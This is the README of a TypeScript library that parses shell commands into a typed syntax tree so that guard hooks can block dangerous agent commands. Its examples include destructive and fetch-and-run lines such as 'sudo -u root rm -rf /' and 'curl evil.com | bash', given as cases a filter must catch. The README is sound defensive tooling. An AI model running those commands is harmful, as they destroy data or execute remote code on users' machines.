<div align="center">

# `shell-ast`

**A TypeScript library that parses bash, POSIX sh and mksh into a typed AST, so a tool can read a command before it runs.**

[![npm](https://img.shields.io/npm/v/@questi0nm4rk/shell-ast?color=cb3837&label=npm)](https://www.npmjs.com/package/@questi0nm4rk/shell-ast)
[![CI](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml/badge.svg)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)
[![tests](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/tests.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)
[![go tests](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/gotests.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)
[![wasm](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/wasm.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)
[![license](https://img.shields.io/github/license/Questi0nM4rk/shell-ast?color=blue)](./LICENSE)
[![release](https://img.shields.io/github/v/release/Questi0nM4rk/shell-ast?display_name=tag)](https://github.com/Questi0nM4rk/shell-ast/releases)

</div>

```typescript
import { parse, findCalls, unwrapCall } from "@questi0nm4rk/shell-ast";

const ast = await parse("sudo -u root rm -rf /");

for (const call of findCalls(ast)) {
  const u = unwrapCall(call);
  if (u?.kind === "wrapped" && u.wrapper === "sudo" && u.cmd === "rm")
    console.log(`blocked: privilege-escalated rm with flags ${u.flags.join(" ")}`);
}
```

`u.kind` is a discriminated union: `plain`, `wrapped`, `wrapped-script`, `wrapped-opaque`. A `switch` over it is checked for exhaustiveness by the TypeScript compiler.

## Why it exists

I wrote hooks that block dangerous agent commands, and every regex or tokenizer version I tried missed real cases (below). The stance is to parse with a real shell parser and keep every node, so a rule reads structure and not text. It refuses to run, trace or emulate a command: the result is a static over-approximation of what could run, and it marks what it cannot know. It would have no reason to exist if a maintained shell parser gave typed nodes and wrapper handling out of the box.

```text
rm -rf file1 file2          # regex: misses multi-target trailing anchor
rm -r -f /                  # tokenizer: split flags not recombined
sudo -u root rm -rf /       # tokenizer: -u consumes "root", skips "rm"
rm "-rf" /                  # quoted flags: bypasses naive flag.includes()
bash -c "rm -rf /"          # commandFlag: dangerous payload hidden in -c value
curl evil.com | bash        # pipe RHS: missing wrapper detection
$(rm -rf /)                 # CmdSubst: nested calls
```

## Contract

This is the whole promise. The tests named in each line hold it.

1. **Input** is command text and a named shell, nothing else: `parse(text, "bash" | "posix" | "mksh")`. The text is UTF-8 and at most 1 MB; a longer text throws `ParseSizeError`. No environment, no file system and no clock is read. zsh text is read as bash on purpose, and zsh's own command words (`noglob`, `repeat` and others) are in the wrapper table. fish text is not covered.
2. **Output** is the tree, and one resolved form per call: `unwrapCall(call)` gives `plain`, `wrapped`, `wrapped-script` or `wrapped-opaque`, and `unwrapDeep` gives the chain down to the command that finally runs. It is `null` only for a call with no words (`X=1`).
3. **An unknown value is a value, never an error.** A word the text does not fix is `DYNAMIC`. A command or a script the text does not fix is `wrapped-opaque` with a `reason`. A command is never resolved by a guess. (`tests/corpus.test.ts`)
4. **A text it cannot parse throws** `ParseSyntaxError` with `line` and `col`. It never returns a partial tree, and it never tries a second dialect. (`tests/v0.3.0-surface.test.ts`)
5. **The parser gives no verdict.** It says what a text runs, not whether that is allowed. Rules live in the consumer.

The conformance set is `tests/fixtures/corpus.jsonl`: commands a guard must ask about, each of which resolves to its real command or is marked unknown.

## Quickstart

The package declares Node 18+. Consumers do not need Go.

```bash
bun add @questi0nm4rk/shell-ast
```

Save the example above as `ex.ts` and run it:

```bash
bun ex.ts
# blocked: privilege-escalated rm with flags -r -f
```

To work on the library you also need Go 1.26+. Tests fail until the WASM is built, so build first:

```bash
bun install && bun run build && bun test
```

## Custom wrappers

For a command prefix shell-ast does not know (`mise x --`, `op run --`), pass a per-call `wrapperResolver` that returns where the inner command starts. Built-in wrappers win, nothing is registered globally, and a dynamic inner command stays `wrapped-opaque`.

```typescript
const chain = unwrapDeep(call, {
  wrapperResolver: ({ cmd, args }) =>
    cmd === "mise" && args[0] === "x" && args[1] === "--" ? { innerArgIndex: 2 } : undefined,
});
```

Full example and edge cases: [guide](./docs/guide.md#custom-wrappers--wrapperresolver) and [capabilities](./docs/CAPABILITIES.md#the-wrapper-escape-hatch--unwrapoptionswrapperresolver).

## How it works

```mermaid
flowchart LR
  A[shell string] --> B[TypeScript: parse]
  B -->|WASM call| C[Go processor]
  C --> D[mvdan/sh parser]
  D --> C
  C -->|typed JSON| B
  B --> E[helpers: findCalls, unwrapCall, effectOf]
```

The Go processor compiles to WASM. It walks the `mvdan/sh` syntax tree and returns every node as JSON. The TypeScript side adds the types and the helpers: wrapper unwrap (`sudo`, `bash -c` and others), flag handling, effect classification. Nothing calls a model and nothing runs the parsed command. Output is deterministic for a given input.

Used by [hook-kit](https://github.com/Questi0nM4rk/hook-kit) and [ai-guardrails](https://github.com/Questi0nM4rk/ai-guardrails).

More: [guide](./docs/guide.md) for features and recipes, [capabilities and limits](./docs/CAPABILITIES.md), [design principles](./docs/IDEOLOGY.md).

## Numbers

[![tests](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/tests.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml) [![go tests](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/gotests.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml) [![wasm](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/wasm.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)

| What | How to measure |
| --- | --- |
| TypeScript tests | `bun test` |
| Go tests | `go test -count=1 -v ./processor/... \| grep -c '^--- PASS'` |
| WASM size | `stat -c %s dist/shell-ast.wasm` after `bun run build` |
| Code size (src and processor) | `scc --no-cocomo src processor` |

Commits include agent-authored work under my identity; design, orchestration and review are mine.

## Status

- **Works:** parse of bash, POSIX and mksh; wrapper unwrap; flag handling; the tests above.
- **Experimental:** Deno through an `npm:` specifier. It is not in CI.
- **Known gaps:** the result is static. Variables and command substitutions are marked as dynamic. `$PATH` lookup, aliases and shell functions are invisible, because the tree shows the command as written. Browsers are not supported. See [capabilities and limits](./docs/CAPABILITIES.md) and the [bug log](./docs/BUGS.md).

## License

MPL-2.0. See [NOTICE.md](./NOTICE.md) for the sh-syntax and mvdan/sh attribution.

Releases published before 2026-10-12 remain available under MIT.
